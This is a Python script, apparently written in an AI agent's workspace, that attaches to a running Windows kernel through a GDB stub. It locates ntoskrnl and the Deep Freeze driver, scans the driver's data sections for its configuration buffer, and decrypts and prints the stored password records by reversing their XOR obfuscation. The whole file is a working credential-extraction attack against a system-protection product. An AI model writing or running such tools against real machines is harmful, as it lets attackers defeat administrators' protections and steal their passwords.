import sys, struct, time
sys.path.insert(0, r'C:/Users/Administrator/Documents/deepseek-harness/default-workspace')
import gdbstub

st = gdbstub.Stub(timeout=20)
try:
    print('stop', st.send('s')[:40])
    g = st.regs()
    qs = [int.from_bytes(g[i:i+8], 'little') for i in range(0, len(g)-4, 8)]
    print('rsp', hex(qs[19]) if len(qs) > 19 else '?')
    def kptr(v): return 0xffff800000000000 <= v <= 0xffffffffffffffff

    # find ntoskrnl base from a RIP scan: use IDT? simpler: read from known module list via a register?
    # Use armed method: scan down from RIP for MZ/PE
    # qs index 16 is RIP in the g packet layout used earlier
    rip = qs[16]
    print('rip', hex(rip))
    nt = None
    base = rip & ~0x1fffff
    for i in range(400):
        a = base - i * 0x200000
        if a < 0xffff800000000000: break
        try:
            d = st.mem(a, 0x200)
        except Exception:
            continue
        if d[:2] == b'MZ':
            e = struct.unpack_from('<I', d, 0x3c)[0]
            if e + 4 <= len(d) and d[e:e+4] == b'PE\0\0':
                nt = a; print('nt', hex(nt)); break
    if not nt:
        raise SystemExit('nt not found')

    HEAD = nt + 0xC2A2B0
    cur = struct.unpack('<Q', st.mem(HEAD, 8))[0]
    df = None
    while cur != HEAD:
        ent = st.mem(cur, 0x70)
        base_dll = struct.unpack_from('<Q', ent, 0x30)[0]
        ln = struct.unpack_from('<H', ent, 0x58)[0]; p = struct.unpack_from('<Q', ent, 0x60)[0]
        try: name = st.mem(p, ln).decode('utf-16le', 'replace')
        except Exception: name = ''
        if 'DeepFrz' in name:
            df = base_dll; print('DeepFrz', hex(df)); break
        cur = struct.unpack_from('<Q', ent, 0)[0]
    if not df: raise SystemExit('DeepFrz not found')

    hdr = st.mem(df, 0x400)
    e = struct.unpack_from('<I', hdr, 0x3c)[0]
    nsec = struct.unpack_from('<H', hdr, e+6)[0]; optsz = struct.unpack_from('<H', hdr, e+0x14)[0]
    hdr = st.mem(df, e+0x18+optsz+nsec*40)
    secs = []
    for i in range(nsec):
        so = e+0x18+optsz+i*40
        name = hdr[so:so+8].rstrip(b'\0').decode('latin1', 'replace')
        va = struct.unpack_from('<I', hdr, so+12)[0]; vs = struct.unpack_from('<I', hdr, so+8)[0]
        secs.append((name, va, vs))
    print('sections', [(s[0], hex(s[1]), hex(s[2])) for s in secs])

    def step(s): return (((s // 0xb1) * 2 + (s % 0xb1) * 0x7f55) & 0xFFFF)

    for nm, va, vs in [s for s in secs if s[0] in ('.data', '.rdata')]:
        try: buf = st.mem(df + va, vs)
        except Exception as ex:
            print('read sec fail', nm, ex); continue
        for off in range(0, len(buf) - 8, 8):
            v = struct.unpack_from('<Q', buf, off)[0]
            if not kptr(v): continue
            try:
                X = struct.unpack('<Q', st.mem(v + 0x300, 8))[0]
                if not kptr(X): continue
                bp = struct.unpack('<Q', st.mem(X + 0x80078, 8))[0]
                if not kptr(bp): continue
                size = struct.unpack('<I', st.mem(X + 0x80080, 4))[0]
                if size != 47543: continue
                head = st.mem(bp, 16)
                if head[:4] != bytes.fromhex('b7b91217'): continue
                print('FOUND sec=%s off=%#x rva=%#x v=%#x X=%#x buf=%#x head=%s' %
                      (nm, off, va + off, v, X, bp, head.hex()))
                # decode first records to confirm
                data = st.mem(bp, 47543)
                for i in range(20):
                    r = 0x3AA + i * 0x92
                    rid = struct.unpack_from('<I', data, r)[0]
                    seed = struct.unpack_from('<I', data, r + 0x0c)[0]
                    ln = struct.unpack_from('<H', data, r + 0x10)[0]
                    s = seed; out = ''
                    if 2 <= ln <= 0x82 and ln % 2 == 0:
                        for k in range((ln - 2)//2):
                            s = step(s)
                            out += chr(data[r + 0x12 + 2*k] ^ (s & 0xff))
                    if rid or seed or ln:
                        print('   rec', i, 'id=%08X' % rid, 'seed=%08X' % seed, 'pw=%r' % out)
            except Exception:
                continue
    try: st.send('D', wait=False)
    except Exception: pass
finally:
    try: st.s.close()
    except Exception: pass
